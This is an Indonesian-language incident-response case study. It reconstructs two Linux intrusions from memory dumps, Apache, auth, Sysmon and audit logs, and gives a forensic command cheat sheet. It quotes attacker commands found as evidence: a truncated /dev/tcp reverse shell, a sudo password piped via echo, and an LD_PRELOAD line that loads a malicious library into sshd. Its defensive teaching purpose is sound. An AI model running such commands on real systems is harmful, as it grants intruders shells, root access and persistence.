# Studi Kasus DFIR Linux: Merangkai Rantai Serangan dari Banyak Sumber

## Kenapa Ini Penting

Teori forensik baru benar-benar terasa saat dipakai membongkar serangan nyata. Tidak ada satu artefak pun yang menceritakan keseluruhan insiden. Memori berkata satu hal, log berkata hal lain, audit melengkapi sudut ketiga. Keterampilan inti seorang DFIR analyst adalah menggabungkan semua itu pada satu sumbu waktu sampai muncul narasi utuh: siapa masuk, lewat mana, melakukan apa, dan meninggalkan apa.

Tulisan ini membedah dua kasus serangan Linux dari sudut investigasi, untuk menunjukkan bagaimana korelasi multi-sumber bekerja dalam praktik dan pelajaran yang bisa dipetik.

---

## Kasus 1: Server E-commerce yang Ditambang

Sebuah server web Ubuntu (Apache 2.4, PHP, MySQL) di AWS EC2 memicu alert: monitoring menandai lalu lintas keluar ke mining pool kripto dan CPU melonjak ke 90 persen antara pukul 18:00 sampai 19:00. Tim mengumpulkan dump memori, log Apache, koleksi Velociraptor, dan audit log.

**Mulai dari jaringan.** Investigasi dibuka dengan koneksi TCP di memori (`linux.sockstat`). Muncul koneksi mencurigakan ke IP publik di port tak lazim. Data diperkaya dengan artefak Velociraptor yang menambahkan info proses: proses bernama `smd` dengan `Exe: /memfd: (deleted)` dan call chain `systemd -> cron -> sh -> run-one -> python3`. Tanda `/memfd:` langsung berteriak malware fileless yang dijalankan via cron.

**Lacak titik masuk.** Log Apache di-grep untuk pola shell dan memunculkan request dengan pola `.%2e/` (path traversal) menuju `/bin/sh`. Versi `Apache/2.4.49` yang terlihat di environment variable proses (`linux.envvars`) langsung mengarah ke CVE-2021-41773. Salah satu request bahkan memakai User-Agent `Nmap Scripting Engine`, bukti web app discan sebelum dieksploitasi.

**Bongkar payload di memori.** `linux.psaux` memetakan pohon proses jahat yang lengkap, dari cron sampai proses miner. `linux.malfind` mengonfirmasi region rwx terinjeksi. Segmen memori di-dump (`linux.proc.Maps --dump`), lalu di-`strings` dan di-grep untuk IoC. Hasilnya membongkar log XMRig lengkap dengan wallet Monero dan reverse shell `bash -i >& /dev/tcp/...`. Script Python jahatnya ternyata memakai `memfd_create` (syscall 319) untuk mengeksekusi payload tanpa menyentuh disk, menyamar sebagai proses `smd`.

**Rangkai timeline dengan audit.** Audit log digabung dan dianalisis dengan Zircolite (tool SIGMA untuk auditd), lalu didetailkan dengan `ausearch`. Hasil akhirnya timeline rapi:

| Waktu (UTC) | Aksi |
|-------------|------|
| 18:08:24 | RCE berhasil lewat CVE-2021-41773 |
| 18:15:23 | linpeas dijalankan untuk enumerasi privesc |
| 18:20:50 | `/etc/sudoers` disunting untuk privesc |
| 18:25:18 | User `john` dibuat dengan UID 0 |
| 18:27:27 | `openssh-server` diinstall |
| 18:32:40 | Kunci SSH attacker ditanam di authorized_keys |
| 18:34:00 | john login via SSH |
| 18:35:44 | Cron persistence ditambahkan |

Narasi utuh: scan Nmap, eksploitasi Apache, reverse shell, privesc lewat sudoers, akun backdoor UID 0, persistence lewat SSH dan cron, dan penambangan XMRig fileless.

---

## Kasus 2: Hacktive Legion, Serangan yang Lebih Canggih

Kasus kedua adalah server Ubuntu menjalankan PostgreSQL. SOC mendeteksi lalu lintas anomali: akses SSH tak sah, perintah mencurigakan, komunikasi ke IP eksternal, dan interaksi database. Server diisolasi, dump memori dan log Sysmon for Linux diambil.

**Akses awal: brute force.** `auth.log` di-analisis untuk menemukan sumber serangan:

```
grep "Failed password" auth.log | awk '{print $(NF-3)}' | sort | uniq -c
```

Satu IP muncul 122 kali sebagai sumber `Failed password`, jelas brute force, dan akhirnya berhasil masuk sebagai user `kevin`.

**Foothold Meterpreter.** Bash history kevin memuat payload Python ber-base64. Setelah didekode, ternyata stager Meterpreter Python yang mengunduh stage dari C2 dan mendekripsinya dengan RC4. Di Sysmon, proses ini adalah `python3.8` yang berulang kali konek ke IP C2 (Event ID 3).

**Privilege escalation dan jebakan PPID.** Eskalasi dilakukan dengan mengirim password ke sudo (`echo "december" | sudo -S python3 ...`). Di sinilah pelajaran teknis penting muncul: Sysmon mencatat ParentProcessId yang menunjuk ke proses hantu yang tidak pernah tercatat dan tidak ada di tabel proses. PPID yang benar menurut kernel (`linux.psaux`) berbeda. Untuk relasi parent child, kernel lebih dipercaya daripada field Sysmon.

**Persistence lewat LD_PRELOAD.** Proses python root menulis `/usr/lib/sshd.so` lalu menambahkan ke `.bashrc`:

```
LD_PRELOAD=/usr/lib/sshd.so sshd &
```

Sysmon Event 11 mencatat pembuatan file `.so` itu. Analisis memori membongkar isinya: memory map proses sshd jahat menampilkan region rwx besar, dan dump region itu di-scan YARA, yang trigger rule `mettle` (Meterpreter native Linux). `strings` mengonfirmasi dengan path source `/mettle/mettle/src/...`.

**Eksfiltrasi.** Dari mettle, attacker bergerak ke database (`sudo -u postgres psql`). Log PostgreSQL membongkar query eksfiltrasi yang menarget data user tertentu.

Narasi utuh: brute force SSH, foothold Meterpreter Python, privesc ke Meterpreter root, persistence mettle `sshd.so` lewat LD_PRELOAD, dan eksfiltrasi data dari PostgreSQL.

---

## Pelajaran Lintas Kasus

Beberapa prinsip yang berlaku di kedua kasus dan layak dipegang:

**Mulai dari yang volatil.** Banyak bukti penting (proses fileless, koneksi C2, history yang dihapus) hanya ada di RAM. Dump memori sedini mungkin.

**Korelasi adalah kuncinya.** Tidak ada artefak tunggal yang lengkap. Memori, Sysmon, auditd, journal, log aplikasi, dan koleksi Velociraptor saling menambal. Timeline kuat lahir dari menggabungkan semuanya pada sumbu waktu UTC.

**Hati-hati field yang menyesatkan.** ParentProcessId Sysmon bisa berupa proses hantu. PPID kernel (`linux.psaux`) lebih bisa dipercaya untuk relasi proses.

**Kenali pola fileless.** `memfd_create` (syscall 319), `Exe: /memfd: (deleted)`, region rwx tanpa file ter-map, symlink `/proc/<pid>/exe` berawalan `/memfd:` adalah tanda eksekusi tanpa menyentuh disk.

**Versi software berarti.** Apache 2.4.49 langsung menunjuk CVE-2021-41773. Versi agent seperti `XMRig/6.19.3` membantu atribusi.

---

## Kesalahan Umum

**1. Menyelidiki satu artefak terisolasi.** Kesimpulan dari satu sumber sering salah. Selalu silang cek antar sumber.

**2. Tidak menstandarkan waktu ke UTC.** Timeline dari sumber dengan zona waktu campur akan kacau urutannya.

**3. Percaya buta pada parent process tool deteksi.** Verifikasi hierarki dengan memori sebelum menyimpulkan siapa menjalankan apa.

**4. Berhenti di titik masuk.** Serangan sungguhan punya banyak tahap setelah foothold: privesc, persistence, eksfiltrasi. Telusuri sampai habis.

**5. Mengabaikan analisis memori.** Tanpa memori, payload fileless dan kode terinjeksi tetap tak terlihat.

---

## Kartu Referensi Cepat

```
# Titik masuk dari log
grep "Failed password" auth.log | awk '{print $(NF-3)}' | sort | uniq -c
grep -E "(bin/sh)|(bin/bash)" apache/access_log

# Pohon proses dan jaringan dari memori
python3 vol.py -q -f dump linux.psaux
python3 vol.py -q -f dump linux.sockstat
python3 vol.py -q -f dump linux.envvars --pid <pid>

# Bongkar payload
python3 vol.py -q -f dump linux.malfind --pid <pid>
python3 vol.py -q -f dump linux.proc.Maps --pid <pid> --dump
strings -a segmen.dmp | grep <ioc>

# Timeline file dan audit
find <dir> -type f -newermt 'YYYY-MM-DD HH:MM:SS'
ausearch --syscall EXECVE -if audit_full.log -i --start <date> 'HH:MM:SS'
```

Pegangan akhir: investigasi yang baik bukan soal menemukan satu bukti penentu, melainkan merangkai banyak potongan dari memori, log, dan audit menjadi satu narasi yang konsisten di sepanjang waktu.

---

## Referensi

- [Volatility 3: dokumentasi resmi](https://volatility3.readthedocs.io/en/latest/)
- [Zircolite: SIGMA-based detection untuk log Linux](https://github.com/wagga40/Zircolite)
- [CVE-2021-41773: Apache path traversal dan RCE](https://nvd.nist.gov/vuln/detail/CVE-2021-41773)
- [Velociraptor: digital forensics dan incident response](https://docs.velociraptor.app/)
- [MITRE ATT&CK: matriks taktik dan teknik](https://attack.mitre.org/)
